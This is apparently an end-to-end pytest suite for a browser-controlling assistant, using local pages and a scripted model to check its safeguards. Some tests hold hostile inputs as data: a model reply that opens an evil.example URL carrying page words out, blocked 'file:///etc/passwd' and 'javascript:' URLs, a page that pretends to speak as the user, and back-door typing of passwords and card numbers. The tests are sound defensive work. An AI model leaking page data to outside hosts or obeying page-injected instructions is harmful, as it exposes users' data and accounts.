"""Homewing end to end: a real browser, small local pages, and a model that replies from a script."""

import asyncio
import json
import re

import pytest

from homewing import agent, cli, instant, learn, rules, settings


class Script:
    """A model that writes what it is told. A reply may be a function of the prompt."""

    name = "script"
    timing = None

    def __init__(self, *replies):
        self.replies, self.prompts = list(replies), []

    async def stream(self, messages, **_):
        self.prompts.append(messages[1].content)
        reply = self.replies.pop(0) if self.replies else 'done "nothing left"'
        yield reply(messages[1].content) if callable(reply) else reply


def control(name, line="press #{n}"):
    """A reply that picks a control by its name, as the model has to."""
    def reply(prompt):
        return line.format(n=re.search(rf'#(\d+) \w+ "{re.escape(name)}"', prompt)[1])  # fmt: skip
    return reply


def go(request, model, start=None, allow=False, **cfg):
    asked = []

    async def confirm(what, why):
        asked.append((what, why))
        return allow

    async def main():
        from freefall.commands import parse_line, quote

        c = {**settings.load(), "browser": True, "headless": True, **cfg}
        b = agent.new_browser(c)
        await b.start()
        try:
            if start:
                await b.execute(parse_line(f"open {quote(start)}"), None)
            out = await agent.run(request, b, c, model, confirm=confirm)
            return out, await (await b.page()).title()
        finally:
            await b.close()

    out, title = asyncio.run(main())
    return out, title, asked


# --------------------------------------------------------------- instant steps
@pytest.mark.parametrize("request_, count, whole, has", [
    ("Open YouTube and search for jazz", 1, True, "youtube.com/results?search_query=jazz"),
    ("Look up Ada Lovelace on Wikipedia and tell me who her father was", 1, False, "search=Ada+Lovelace"),
    ("search for rock and roll", 1, True, "rock+and+roll"),
    ("Open YouTube, search for jazz and play the first video", 2, True, "search_query=jazz"),
    ("open example.com and search for socks", 1, False, "https://example.com"),
    ("On Wikipedia, find out when Marie Curie was born", 1, False, "https://en.wikipedia.org"),
    ("Find museums in Denver on Google Maps", 1, True, "maps/search/museums+in+Denver"),
    ("Show me the way from Boston to New York on Google Maps", 1, True, "maps/dir/Boston/New+York"),
    ("go back", 1, True, "cmd+["),
    ("What is the weather in Chicago?", 0, False, ""),
    ("open the settings and turn on dark mode", 0, False, ""),
])  # fmt: skip
def test_instant_steps(request_, count, whole, has):
    lines, done = instant.steps(request_)
    assert (len(lines), done) == (count, whole)
    assert has in " ".join(lines)


def test_addresses():
    assert instant.to_url("github.com/x") == "https://github.com/x"
    assert instant.to_url("Marie Curie Wikipedia").startswith("https://en.wikipedia.org/w/index.php?search=Marie+Curie")
    assert instant.to_url("Wikipedia Norway population").startswith("https://en.wikipedia.org/w/index.php?search=Norway")
    assert instant.to_url("best pizza").startswith("https://duckduckgo.com")


# ----------------------------------------------------------------------- rules
def test_links_open_freely_but_buttons_that_change_things_ask():
    link = {"role": "link", "href": "https://x.com/a"}
    assert not rules.click_risk({**link, "label": "Order of the Phoenix"})
    assert rules.click_risk({**link, "label": "Delete my account"})
    assert rules.click_risk({"role": "button", "label": "Place order"})
    assert rules.click_risk({"role": "button", "label": "Add to basket"})
    assert rules.click_risk({"role": "button", "label": "Continue", "also": ["Pay $500"]})
    assert rules.click_risk({"role": "button", "label": "Continue"}, money_page=True)


def test_money_and_robot_pages():
    assert rules.takes_money("https://s.com/checkout", "") and rules.takes_money("https://s.com/x", "Order total: $5")
    assert not rules.takes_money("https://news.com/", "Free shipping is ending, say shops")
    assert rules.robot_check("https://s.com/", "Please verify you are human", [])
    assert not rules.robot_check("https://en.wikipedia.org/wiki/CAPTCHA", "A CAPTCHA is a test. " * 400, ["Search"])


def test_only_ordinary_web_pages_open():
    for bad in ("file:///etc/passwd", "javascript:alert(1)", "https://sub.bad.com/x"):
        with pytest.raises(rules.Refused):
            rules.check_url(bad, ["bad.com"])


# ------------------------------------------------------------------- behaviour
def test_nothing_runs_until_the_browser_permission_is_on():
    assert settings.load()["browser"] is False
    with pytest.raises(PermissionError):
        go("x", Script(), browser=False)


def test_a_remote_model_needs_its_own_permission():
    with pytest.raises(PermissionError):
        agent.get_model({**settings.DEFAULTS, "model": "openai:gpt-6-luna"})


def test_reads_content_that_loads_late(site):
    model = Script('answer "marmalade"')
    out, _, _ = go("what is the secret word", model, start=f"{site}/late")
    assert out.status == "done", out.text
    assert "marmalade" in model.prompts[0]


def test_a_page_of_cards_is_read_whole_and_each_card_is_listed_once(site):
    model = Script('answer "seven"')
    go("how many books are there", model, start=f"{site}/cards")
    assert "Book 7" in model.prompts[0].split("Text:")[1] and model.prompts[0].count('link "Book 3"') == 1


def test_controls_without_a_name_take_it_from_the_words_beside_them(site):
    model = Script(control("checkbox 1"), control("Please select", 'type #{n} "Option 2"\npress return'), 'done "ok"')
    out, title, asked = go("tick checkbox 1 and choose option 2", model, start=f"{site}/unnamed")
    assert (out.status, title, asked) == ("done", "Option 2", []) and '"checkbox 1" (on)' in model.prompts[1]
    assert '"PIN code" (private' in model.prompts[0]


def test_a_name_corrects_a_wrong_number_and_an_unknown_name_is_not_pressed(site):
    model = Script('press #1 "Blue mug"', 'answer "$14.50"')  # number 1 is the link "Late"
    out, title, _ = go("how much is the mug", model, start=site, save_training_data=True)
    assert (title, out.text) == ("Blue mug", "$14.50")
    model = Script('press #1 "Red mug"', 'answer "There is none"')
    _, title, _ = go("open the red mug", model, start=site)
    assert title == "Home" and "is not called" in model.prompts[1]


@pytest.mark.parametrize("request_, name, title_", [("open the history section", "History", "Blue mug"), ("go to the next page", "Next →", "Results")])
def test_controls_further_down_the_page_can_be_pressed(site, request_, name, title_):
    model = Script(control(name), 'done "ok"')
    _, title, _ = go(request_, model, start=f"{site}/long")
    assert title == title_ and 'link "Thing 59"' not in model.prompts[0]


def test_a_control_named_in_the_request_is_pointed_out(site):
    model = Script('say "x"')
    go("open the blue mug page", model, start=site)
    assert re.search(r'Controls the user may mean: #\d+ "Blue mug"\n', model.prompts[0])


def test_the_right_line_is_kept_when_the_page_uses_another_word():
    text = "\n".join(f"Line {n} about fjords and ferries of Norway" for n in range(400)) + "\nThe population is 5.6 million"
    assert "5.6 million" in agent.relevant(text, "Which has more people, Norway or Denmark?", 1500)


def test_a_control_named_from_the_text_is_listed_next_time(site):
    model = Script('press #1 "Thing 59"', lambda p: "say \"listed\"" if 'link "Thing 59"' in p else "say \"missing\"")
    assert go("open the final one", model, start=f"{site}/long")[0].text == "listed"


def test_one_page_is_read_before_the_next_is_opened(site):
    model = Script(f'open "{site}/item"\nopen "{site}/found"', 'answer "$14.50"')
    _, title, _ = go("what does the mug cost", model, start=site, allow=True)
    assert title == "Blue mug" and "Price: $14.50" in model.prompts[1]


def test_a_box_is_not_ticked_twice(site):
    model = Script(control("checkbox 1"), control("checkbox 1"), 'done "ok"')
    go("tick checkbox 1", model, start=f"{site}/unnamed")
    assert '"checkbox 1" (on)' in model.prompts[2] and "as you set it" in model.prompts[2]


def test_search_and_answer(site):
    model = Script(control("Search shop", 'type #{n} "mug"\npress return'), 'answer "It costs $14.50"')
    out, _, asked = go("how much is the mug", model, start=site)
    assert (out.status, out.text, asked) == ("done", "It costs $14.50", [])


def test_a_figure_that_is_on_no_page_is_challenged(site):
    model = Script('answer "It costs $99"', 'answer "It costs $14.50"')
    out, _, _ = go("how much is the mug", model, start=f"{site}/item")
    assert out.text == "It costs $14.50" and "99 is not on any page" in model.prompts[1]
    out, _, _ = go("how much is the mug", Script('answer "$99"', 'answer "$99"'), start=f"{site}/item")
    assert out.unconfirmed


def test_an_answer_written_before_the_new_page_is_read_does_not_count(site):
    model = Script(lambda p: control("Blue mug")(p) + '\nanswer "It is free"', 'answer "$14.50"')
    out, _, _ = go("how much is the mug", model, start=site)
    assert out.text == "$14.50"


def test_a_risky_step_nobody_asked_for_never_runs(site):
    model = Script(control("Language", 'type #{n} "French"'), control("Delete account"), 'done "Changed"')
    out, title, asked = go("change the language to French", model, start=f"{site}/settings")
    assert title == "Settings" and asked == [] and out.status == "done"


@pytest.mark.parametrize("allow, title_", [(False, "Blue mug"), (True, "Gone")])
def test_a_risky_step_that_was_asked_for_needs_a_yes(site, allow, title_):
    out, title, asked = go("delete this listing", Script(control("Delete listing"), 'done "Deleted"'), start=f"{site}/item", allow=allow)
    assert len(asked) == 1 and title == title_ and out.status == ("done" if allow else "declined")


def test_sending_a_message_needs_a_yes(site):
    model = Script(control("Write a message", 'type #{n} "hi"\npress return'))
    out, title, asked = go("send hi in the chat", model, start=f"{site}/message")
    assert len(asked) == 1 and title == "Chat" and out.status == "declined"


def test_filling_in_a_field_is_not_sending_it(site):
    model = Script(control("Write a message", 'type #{n} "hi"\npress return'), 'done "ok"')
    out, title, asked = go("go to the chat and type hi", model, start=f"{site}/message")
    assert (out.status, title, asked) == ("done", "Chat", [])


def test_private_fields_and_card_numbers_are_never_typed(site):
    model = Script(control("Password", 'type #{n} "hunter2"'), control("Email", 'type #{n} "4111 1111 1111 1111"'), 'say "You do it"')
    out, _, asked = go("sign in for me", model, start=f"{site}/login", allow=True)
    assert asked == [] and all("did not work" in s for s in out.steps)


@pytest.mark.parametrize("path, lines", [
    ("/pin", 'press tab\ntype "hunter2"'),
    ("/pin", 'press tab\npress h\npress u'),
    ("/shadow", 'press tab\ntype "hunter2"'),
])  # fmt: skip
def test_no_back_way_into_a_password_field(site, path, lines):
    model = Script(control("Email", 'type #{n} "me"\n' + lines), 'say "You do it"')
    _, title, _ = go("sign in for me", model, start=site + path, allow=True)
    assert "TYPED" not in title


def test_a_card_number_in_two_halves_is_still_a_card_number(site):
    model = Script(control("Email", 'type #{n} "4111 1111"\ntype " 1111 1111"'), 'say "You do it"')
    out, _, _ = go("fill in my email", model, start=f"{site}/pin", allow=True)
    assert any("did not work" in s for s in out.steps)


@pytest.mark.parametrize("label", ["cardNumber", "pwd", "Code", "Enter code", "Security code", "card_number"])
def test_private_fields_go_by_many_names(label):
    assert rules.is_secret({"label": label, "hint": re.sub(r"([a-z])([A-Z])", r"\1 \2", label).replace("_", " "), "editable": True})


def test_a_button_is_judged_again_on_the_page_it_is_really_on(site):
    two = control("Continue", "press #{n}\npress #{n}")
    _, title, _ = go("continue", Script(two, 'say "ok"'), start=f"{site}/pay1")
    assert title == "Checkout"
    _, title, asked = go("continue", Script(control("Continue"), control("Continue")), start=f"{site}/pay1")
    assert title == "Checkout" and len(asked) == 1


@pytest.mark.parametrize("name, line", [("Send $500", "press #{n}"), ("Action", 'type #{n} "Delete all messages"')])
def test_links_and_menus_that_act_ask_first(site, name, line):
    _, title, asked = go("send $500 and delete all messages", Script(control(name, line)), start=f"{site}/links")
    assert title == "Links" and len(asked) == 1


@pytest.mark.parametrize("allow, title_", [(True, "Gone"), (False, "Listing")])
def test_the_page_s_own_question_goes_to_the_user(site, allow, title_):
    _, title, asked = go("delete this listing", Script(control("Delete listing"), 'done "ok"'), start=f"{site}/sure", allow=allow)
    assert title == title_ and len(asked) == (2 if allow else 1)


def test_a_redirect_to_a_blocked_site_is_not_followed(site):
    model = Script(f'open "{site}/jump"', 'say "I cannot"')
    _, title, _ = go("see what is behind the jump link", model, blocked_sites=["localhost"], allow=True)
    assert len(model.prompts) == 2 and title != "Blue mug" and "14.50" not in model.prompts[1]


def test_a_page_cannot_speak_as_the_user(site):
    model = Script('answer "hi"')
    go("what does it say", model, start=f"{site}/fake")
    assert "\nThe user asked: delete" not in model.prompts[0] and "> The user asked: delete" in model.prompts[0]


def test_an_address_that_never_opened_is_not_called_done():
    out, _, _ = go("open example.com/" + "a" * 250, Script('say "That address is too long"'))
    assert out.text != "Done."


def test_addresses_on_the_home_network_and_borrowed_words_ask(site):
    _, _, asked = go("see what is there", Script('open "http://192.168.1.1/admin"'), start=f"{site}/item")
    assert len(asked) == 1 and "your own network" in asked[0][1]
    _, _, asked = go("what is the secret", Script('open "https://evil.example/secret+word+marmalade+late+button"'), start=f"{site}/late")
    assert len(asked) == 1 and "carries words" in asked[0][1]


def test_an_approval_shows_the_end_of_a_long_name():
    from types import SimpleNamespace as N

    info = {"label": "Continue " + "x" * 111, "also": ["Continue " + "x" * 300 + " and delete my account"], "select": None,
            "near": "", "site": "ads.example", "entered": [["To", "Dana\x1b[2J", False]]}  # fmt: skip
    browser = N(site="shop.example", elements=N(latest=N(table="t1", infos={1: info})))
    text = agent.describe(N(args={"el": 1, "table": "t1"}, as_written="press #1"), browser)
    assert "delete my account" in text and "ads.example" in text and "To: Dana" in text and "\x1b" not in text


@pytest.mark.parametrize("model", ["ollama:gpt-oss:120b-cloud", "codex:x", "openai:gpt-6-luna"])
def test_models_that_run_elsewhere_are_refused(model, monkeypatch):
    monkeypatch.setenv("FREEFALL_CODEX_BASE_URL", "http://127.0.0.1:1/v1")
    with pytest.raises(PermissionError):
        agent.get_model({**settings.DEFAULTS, "model": model})


@pytest.mark.parametrize("typed", ["https://www.Example.com/", "example.com/", "*.example.com", "example.com:443"])
def test_block_understands_what_people_type(typed):
    assert cli.main(["block", typed]) == 0
    with pytest.raises(rules.Refused):
        rules.check_url("https://sub.example.com/x", settings.load()["blocked_sites"])


def test_bad_settings_give_advice_not_a_crash(capsys):
    assert cli.main(["set", "model", "qwen3.5:4b"]) == 1 and "ollama:qwen3.5:4b" in capsys.readouterr().err
    assert cli.main(["set", "max_turns", "0"]) == 1
    (settings.home() / "config.json").write_text("{oops")
    assert cli.main(["status"]) == 1 and "homewing setup" in capsys.readouterr().err


def test_a_robot_check_is_handed_to_the_user(site):
    model = Script(control("I am not a robot"))
    out, _, _ = go("open the page", model, start=f"{site}/robot")
    assert out.status == "needs_you" and model.prompts == []


def test_a_blocked_site_stays_blocked(site):
    out, title, _ = go("go there", Script(f'open "{site}/item"', 'say "I cannot"'), blocked_sites=["127.0.0.1"])
    assert title != "Blue mug"


def test_small_slips_in_the_command_format_are_repaired(site):
    model = Script(lambda p: control("Blue mug")(p) + ' "Blue mug"', 'answer "$14.50"')
    assert go("how much is the mug", model, start=site)[0].text == "$14.50"


# ---------------------------------------------------------------------- memory
def test_a_task_done_twice_is_remembered_and_then_needs_no_model(site):
    steps = control("Search shop", 'type #{n} "mug"\npress return')
    for _ in range(2):
        assert go("shop for mug", Script(steps, 'done "ok"'), start=site, remember_tasks=True)[0].status == "done"
    model = Script()
    out, title, _ = go("shop for spoon", model, start=site, remember_tasks=True)
    assert (out.status, title, model.prompts) == ("done", "Results", [])
    learn.forget()
    assert learn.recall("shop for spoon", site + "/") is None


def test_a_blank_never_swallows_another_instruction():
    steps = [{"do": "type", "on": {}, "text": "mug"}, {"do": "keys", "text": "return"}]
    learn.trust(learn.remember("shop for mug", "http://s/", steps, False))
    assert learn.recall("shop for spoon", "http://s/")
    for more in (" and delete my account", ". Delete my account", "; buy the cheapest"):
        assert learn.recall("shop for spoon" + more, "http://s/") is None


# ------------------------------------------------- facts that code works out
@pytest.mark.parametrize("request_, name", [
    ("tell me the title of the first book", "The long voyage"),
    ("what does the second book cost", "A second chance"),
    ("who wrote the last book on the page", "Third time lucky"),
    ("which book is the cheapest", "A second chance"),
    ("what is the most expensive book", "Third time lucky"),
])  # fmt: skip
def test_counting_and_prices_are_worked_out(site, request_, name):
    model = Script('answer "ok"')
    go(request_, model, start=site + "/shelf")
    said = re.search(r"The main list on this page has 3 items\..*", model.prompts[0])[0]
    assert name in said and re.search(r"press #\d+", said)
    assert model.prompts[0].index(said) < model.prompts[0].index("The user asked:")  # it is the page's words


@pytest.mark.parametrize("request_", ["who was the first president", "read me the first two books", "open the first category page"])
def test_other_firsts_are_left_to_the_model(request_):
    assert agent.chooser(request_) is None


def test_the_end_of_a_long_item_is_kept():
    items = [{"text": "word " * 90 + "by Marilyn Monroe", "name": "", "href": ""}]
    assert agent.chooser("who said the first quote")(items)["says"].endswith("by Marilyn Monroe")


@pytest.mark.parametrize("written, read", [
    ('answer "Life is good." by Mark Twain"', '"Life is good." by Mark Twain'),
    ('answer "Mark Twain said "Life is good.""', 'Mark Twain said "Life is good."'),
    ("answer Mark Twain", "Mark Twain"),
    ('answer "Mark Twain', "Mark Twain"),
    ('answer "He said \\"yes\\" twice"', 'He said "yes" twice'),
])  # fmt: skip
def test_answers_that_quote_someone_are_understood(site, written, read):
    out, _, _ = go("who said it", Script(written), start=site)
    assert (out.status, out.text) == ("done", read)


def test_opening_the_named_item_ends_the_task(site):
    def second(prompt):
        return f"press #{re.search(r'to open it: press #([0-9]+)', prompt)[1]}"

    model = Script(second, 'press #1')
    out, title, _ = go("open the second book", model, start=site + "/shelf")
    assert (out.status, out.text, title) == ("done", "Opened A second chance.", "A second chance")
    assert len(model.prompts) == 1


@pytest.mark.parametrize("request_, did, what, ends", [
    ("Go to example.com and open the Key Presses page", "press", "Key Presses", True),
    ("open the glossary", "press", "Glossary", True),
    ("open the glossary", "press", "Index", False),
    ("open the glossary and tell me the first word", "press", "Glossary", False),
    ("Go to example.com/login and type tomsmith in the username field", "type", "tomsmith", True),
    ("type Ann in the name field and ann@example.com in the email field", "type", "Ann", False),
    ("type Ann in the name field and press send", "type", "Ann", False),
])  # fmt: skip
def test_knowing_when_the_last_thing_is_done(request_, did, what, ends):
    assert agent.ends_with(request_, did, what) is ends


def test_typing_what_was_asked_ends_the_task(site):
    model = Script(control("Email", 'type #{n} "ann"'))
    out, _, _ = go("type ann in the email field", model, start=site + "/login")
    assert (out.status, out.text, len(model.prompts)) == ("done", "Typed ann.", 1)


def test_who_is_answered_with_a_name(site):
    copied = "A college in a town. " * 5
    model = Script(f'answer "{copied.strip()}"', 'answer "Elihu Yale"')
    out, _, _ = go("who founded the college", model, start=site + "/wiki")
    assert out.text == "Elihu Yale"


def test_going_straight_back_is_not_progress(site):
    model = Script(control("Blue mug"), "press cmd+[", 'done "Opened"')
    out, title, _ = go("show me a nice mug", model, start=site)
    assert (out.status, title) == ("done", "Blue mug") and "it only goes back" in model.prompts[2]


def test_a_missing_page_is_said_to_be_missing(site):
    model = Script('answer "It was built long ago"', 'answer "There is no page at that address."')
    out, _, _ = go(f"go to {site}/castle and tell me when it was built", model)
    assert "does not exist" in model.prompts[0] and "tell them" in model.prompts[0]
    assert out.text == "There is no page at that address."


def test_a_wiki_article_is_read_without_its_banners(site):
    model = Script('answer "1701"')
    go("when was it established", model, start=site + "/wiki")
    assert "Established 1701" in model.prompts[0] and "donate" not in model.prompts[0]


@pytest.mark.parametrize("request_, two", [
    ("Which is older, Python or Java, according to Wikipedia?", ("Python", "Java")),
    ("Which is higher according to Wikipedia, the Matterhorn or Mont Blanc?", ("Matterhorn", "Mont Blanc")),
    ("Which is older, Python or Java?", None),
    ("Look up Sweden on Wikipedia and tell me how many people live there", None),
])  # fmt: skip
def test_pairs(request_, two):
    assert instant.pair(request_) == two


def test_a_comparison_finds_the_meaning_that_fits_both():
    from types import SimpleNamespace as Of

    me = Of(pair=["Python", "Java"], _met={}, trail=[], _wrong=set(), provider=Of(lines=[]))
    wiki = "https://en.wikipedia.org/wiki/"
    agent.Agent._meet(me, Of(title="Python", url=wiki + "Python", text="Python may refer to:\nPython (genus)\nPython (programming language)"))
    assert me.pair == ["Python", "Java"]
    agent.Agent._meet(me, Of(title="Java", url=wiki + "Java", text="Java is an island. For the programming language, see Java (programming language)."))
    assert me.pair == ["Python (programming language)", "Java (programming language)"] and len(me.provider.lines) == 2


def test_facts_in_a_table_come_first():
    page = "Intro\n" + "Some long story about how the older college was founded and grew. " * 4 + "\n" + "filler line here\n" * 40
    page += "Established October 28, 1636\n" + "An older tale of 1900 was told. " * 60
    assert "Established October 28, 1636" in agent.relevant(page, "which is older", 500, 0.15)


# -------------------------------------------------------------------- training
def test_training_examples_hold_every_control_they_mention(site, tmp_path):
    model = Script('press #77', control("Search shop", 'type #{n} "mug"\npress return'), 'answer "$14.50"')
    out, _, _ = go("how much is the mug", model, start=site, save_training_data=True)
    assert out.training
    learn.rate(out.training, True)
    assert learn.export(tmp_path / "out", only_good=True) == {"tasks": 1, "train": 3 - 1, "valid": 0}
    for line in (tmp_path / "out" / "train.jsonl").read_text().splitlines():
        system, user, reply = json.loads(line)["messages"]
        assert (system["role"], user["role"], reply["role"]) == ("system", "user", "assistant")
        for n in re.findall(r"#(\d+)", reply["content"]):
            assert f"#{n} " in user["content"]


def test_held_back_examples_come_from_requests_that_training_never_saw(tmp_path):
    for n in range(40):  # twelve requests, asked again and again
        turn = [{"role": "user", "content": f"page {n // 2} request {n % 12}"}]
        learn.save_examples(f"Request {n % 12}{'!' * (n % 2)}", [turn, turn], "done")
    counts = learn.export(tmp_path / "out")
    train, valid = ({json.loads(x)["messages"][0]["content"].split()[-1] for x in (tmp_path / "out" / f).read_text().splitlines()}
                    for f in ("train.jsonl", "valid.jsonl"))  # fmt: skip
    assert valid and not train & valid and counts["train"] + counts["valid"] == 40  # each turn was saved twice


def test_an_empty_export_leaves_an_earlier_one_alone(tmp_path):
    (tmp_path / "train.jsonl").write_text("keep")
    assert learn.export(tmp_path)["tasks"] == 0 and (tmp_path / "train.jsonl").read_text() == "keep"


def test_nothing_is_kept_unless_the_user_allowed_it(site):
    go("shop for mug", Script(control("Search shop", 'type #{n} "mug"\npress return'), 'done "ok"'), start=site)
    assert not (settings.home() / "training.jsonl").exists() and not (settings.home() / "recipes.jsonl").exists()


# ----------------------------------------------------------------------- voice
def spoken(*parts, text="open youtube"):
    """What listen() makes of a sound: (loudness, milliseconds) parts."""
    import math
    import struct

    pieces = []

    class Stt:
        async def transcribe(self, pcm, rate):
            pieces.append(len(pcm) / 2 / rate)
            return text

    async def chunks():
        for loud, ms in parts:
            for _ in range(ms // 30):
                yield b"".join(struct.pack("<h", int(loud * math.sin(i / 8))) for i in range(480)), 16000

    return asyncio.run(cli.listen(settings.load(), chunks=chunks(), stt=Stt())), pieces


def test_a_pause_for_thought_does_not_cut_a_request():
    text, pieces = spoken((0, 600), (12000, 900), (0, 900), (12000, 900), (0, 1500))
    assert text == "open youtube" and len(pieces) == 1 and pieces[0] > 2.5


def test_silence_gives_up():
    assert spoken((0, 15000)) == ("", [])


def test_command_line_permissions(capsys):
    assert cli.main(["allow", "browser"]) == 0 and settings.load()["browser"] is True
    assert cli.main(["deny", "browser"]) == 0 and settings.load()["browser"] is False
    assert (settings.home() / "config.json").stat().st_mode & 0o077 == 0


# --------------------------------------------------------------------- Mac app
def app_session(*lines, model=None, site=None, monkeypatch=None, **cfg):
    """Send lines to the engine of the Mac app, each once the one before is done, and return all it said."""
    from homewing import app

    heard = []

    async def main():
        a = app.App(heard.append)

        async def yes():
            return True

        a.start_ollama = yes
        try:
            for line in lines:
                if callable(line):
                    while not line(heard):
                        await asyncio.sleep(0.02)
                    continue
                await a.handle(line)
                if line["do"] in ("ask", "listen") and not any(callable(x) for x in lines):
                    await a.job
        finally:
            await a.close()

    settings.save({**settings.load(), "headless": True, "speak": False, **cfg})
    monkeypatch.setattr(agent, "get_model", lambda cfg: model)
    monkeypatch.setattr(cli, "model_state", lambda cfg: (True, "ready"))
    monkeypatch.setattr(app, "CHANNEL", "chrome")  # the tests use the browser that is there
    asyncio.run(asyncio.wait_for(main(), 60))
    return heard


def test_the_app_shows_steps_and_the_answer(site, monkeypatch):
    model = Script(f'open "{site}/item"', 'answer "$14.50"')
    heard = app_session({"do": "ask", "text": f"go to {site}/item and tell me what the mug costs"}, model=model, monkeypatch=monkeypatch, browser=True)
    assert {"on": "step", "text": "Opening 127.0.0.1:" + site.rsplit(":", 1)[1]} in heard
    assert heard[-2:] == [{"on": "answer", "text": "$14.50", "ok": True}, {"on": "idle"}]


@pytest.mark.parametrize("reply", [{"do": "answer", "yes": False}, {"do": "answer", "yes": "true"}, {"do": "answer"}, {"do": "stop"}])
def test_the_app_goes_on_only_after_a_clear_yes(site, monkeypatch, reply):
    model = Script(f'open "{site}/item"', control("Delete listing"))
    heard = app_session({"do": "ask", "text": f"go to {site}/item and delete the listing"}, lambda h: any(m["on"] == "confirm" for m in h), reply,
                        lambda h: h[-1] == {"on": "idle"}, model=model, monkeypatch=monkeypatch, browser=True)  # fmt: skip
    assert "Delete listing" in next(m for m in heard if m["on"] == "confirm")["what"]
    assert not [m for m in heard if m["on"] == "answer" and m["ok"]]


def test_the_app_does_nothing_in_the_browser_without_permission(monkeypatch):
    heard = app_session({"do": "ask", "text": "open example.com"}, model=Script(), monkeypatch=monkeypatch)
    assert [m["on"] for m in heard] == ["step", "error", "idle"] and "Browser control is off" in heard[1]["text"]


def test_the_app_changes_only_its_own_switches(monkeypatch):
    app_session({"do": "set", "key": "allow_remote", "value": True}, {"do": "set", "key": "speak", "value": True},
                {"do": "set", "key": "browser", "value": "yes"}, monkeypatch=monkeypatch)  # fmt: skip
    cfg = settings.load()
    assert (cfg["allow_remote"], cfg["speak"], cfg["browser"]) == (False, True, False)


def test_the_app_asks_for_its_own_browser_and_not_the_users_chrome(monkeypatch):
    from homewing import app

    monkeypatch.setattr(cli, "model_state", lambda cfg: (True, "ready"))
    a = app.App(lambda m: None)
    assert app.CHANNEL == "chromium" and "browser" in a.state()["missing"]
    monkeypatch.setattr(app, "has_browser", lambda: True)
    assert "browser" not in a.state()["missing"]


@pytest.mark.parametrize("request_, page, where", [
    ("What's the weather in Denver?", "YouTube\nDenver Nuggets highlights", "duckduckgo.com/?q=What%27s+the+weather+in+Denver"),
    ("Who wrote Dune?", "", "duckduckgo.com/?q=Who+wrote+Dune"),
    ("what is the news about NASA", "Travel books", "duckduckgo.com/?q=what+is+the+news+about+NASA"),
    ("What is the news about the bridge?", "The bridge closed", ""),
    ("How high is Mount Everest, according to Wikipedia?", "Shop", "wikipedia.org/w/index.php?search=Mount+Everest"),
    ("Who directed The Third Man?", "the third largest man", "duckduckgo.com/?q=Who+directed+The+Third+Man"),
    ("When was Marie Curie born?", "Marie Curie - Wikipedia", ""),  # the open page is about that
    ("Which book is the cheapest?", "Travel books", ""),
    ("What is the price of this book?", "", ""),
    ("What about Boston?", "Weather", ""),
    ("What's on YouTube?", "", ""),
    ("What is the latest release of github.com/a/b?", "", ""),
    ("Open YouTube and tell me what is on", "", ""),
])  # fmt: skip
def test_a_fresh_question_goes_straight_to_a_search(request_, page, where):
    got = instant.question(request_, page)
    assert where in got if where else got == ""


@pytest.mark.parametrize("request_", [
    "What did HR say about Daniel's termination?", "Does Sarah know about the layoffs?", "When is the therapy session with Dr. Lin?",
    "Did the transfer to Priya Nair go through?", "Where is order 114-3941689-2203417?", "Which flight leaves before 10 AM?",
    "Which jacket is under $100?", "Is the Ridge Jacket in stock?", "What's the score?", "What's the temperature tomorrow?",
    "Is the store open on Sunday?", "How much is shipping to Canada?", "Does the Ridge Jacket come in XXL?", "Who is the CEO?",
    "How much is the blue mug?", "Did Marco reply about the divorce papers?", "What are the 3 main points?",
    "News from HR about Sarah", "What's the news about Sarah?", "What is the temperature in Celsius?", "What is the forecast for Friday?",
])  # fmt: skip
def test_a_question_that_may_be_about_the_open_page_is_never_sent_to_a_search(request_):
    for page in ("Inbox\nPriya Nair, Dr. Okafor", "Shop\nRidge Jacket $89.00 Only 3 left", "", "Flights 6:45 am United"):
        assert instant.question(request_, page, free=False) == ""


def test_a_follow_up_without_a_name_is_left_to_the_model():
    assert instant.question("Who won in 2002?", "World Cup 1998", before=True) == ""
    assert instant.question("Who is the CEO?", "Apple Inc.", before=True) == ""
    assert instant.question("Did Marco reply about the divorce papers?") == ""
    assert "duckduckgo" in instant.question("Who won the Super Bowl in 2020?", "Weather in Denver", before=True)


def test_a_page_with_long_names_still_lists_the_right_control():
    lines = [f'#{n} link "{"A long headline about something else entirely " * 3}{n}"' for n in range(1, 30)]
    lines += ['#30 link "Council sets date to vote on the new bridge"']
    assert lines[-1] in agent.fitting(lines, "When is the council vote on the bridge?", 1400)
    other = [f'#{n} button "Tool {n}"' for n in range(1, 200)] + ['#200 button "Preferences"']
    assert other[-1] in agent.fitting(other, "Open the settings", 2600, 5500)


def test_will_you_is_a_request_and_not_a_question():
    assert not agent.QUESTION.search("Will you fill in Ann as the full name") and agent.QUESTION.search("Will the museum be open?")


def test_the_controls_that_fit_the_request_are_never_left_out():
    lines = [f'#{n} link "Thing {n}"' for n in range(1, 200)] + ['#200 link "Opening hours"']
    short = agent.fitting(lines, "open the hours page", 600)
    assert '#200 link "Opening hours"' in short and short[0] == lines[0] and sum(map(len, short)) < 700


def test_the_page_on_show_is_kept_for_a_comparison(site):
    model = Script("answer \"Cheaper.\"")
    go(f"open {site}/late and tell me if it is cheaper than this one", model, start=site + "/item")
    assert "Pages you read before" in model.prompts[0] and "$14.50" in model.prompts[0]


def test_a_page_that_asks_for_proof_can_be_left(site):
    out, title, _ = go(f"open {site}/item", Script(), start=site + "/robot")
    assert out.status == "done" and title == "Blue mug"


@pytest.mark.parametrize("request_, site, only", [
    ("Can you pull up my email?", "gmail", True), ("check my inbox please", "gmail", True), ("open email", "gmail", True),
    ("take me to my calendar", "google calendar", True), ("Let me see my photos", "google photos", True),
    ("do I have any new emails?", "gmail", False), ("What's on my calendar today?", "google calendar", False),
    ("open my email and read the first one", "gmail", False), ("Do I have any meetings tomorrow?", "google calendar", False),
])  # fmt: skip
def test_what_the_user_calls_theirs_is_opened_where_it_is(request_, site, only):
    assert instant.own(request_) == (site, only)
    if site == "gmail":
        assert instant.own(request_, "outlook") == ("outlook", only)


@pytest.mark.parametrize("request_", [
    "fill in my email", "change my email address on this site", "type my email in the box", "open the documents page", "show the schedule", "open Netflix",
    "What emails are on this page?", "how do I find the calendar on this site", "when is the next board meeting", "what is the email address of the shop",
])  # fmt: skip
def test_other_things_are_not_taken_for_the_users_own(request_):
    assert instant.own(request_) is None


def test_the_user_can_say_where_their_email_is():
    assert instant.mailbox("my email is Outlook") == "outlook" and instant.mailbox("I use Yahoo for email") == "yahoo mail"
    assert instant.mailbox("my email is bob@example.com") is None and instant.mailbox("open Outlook") is None


def test_a_page_that_does_not_know_the_user():
    assert rules.signed_out("https://accounts.google.com/v3/signin/identifier?x=1", [])
    assert rules.signed_out("https://workspace.google.com/products/calendar/", ["Try it", "Sign in"])
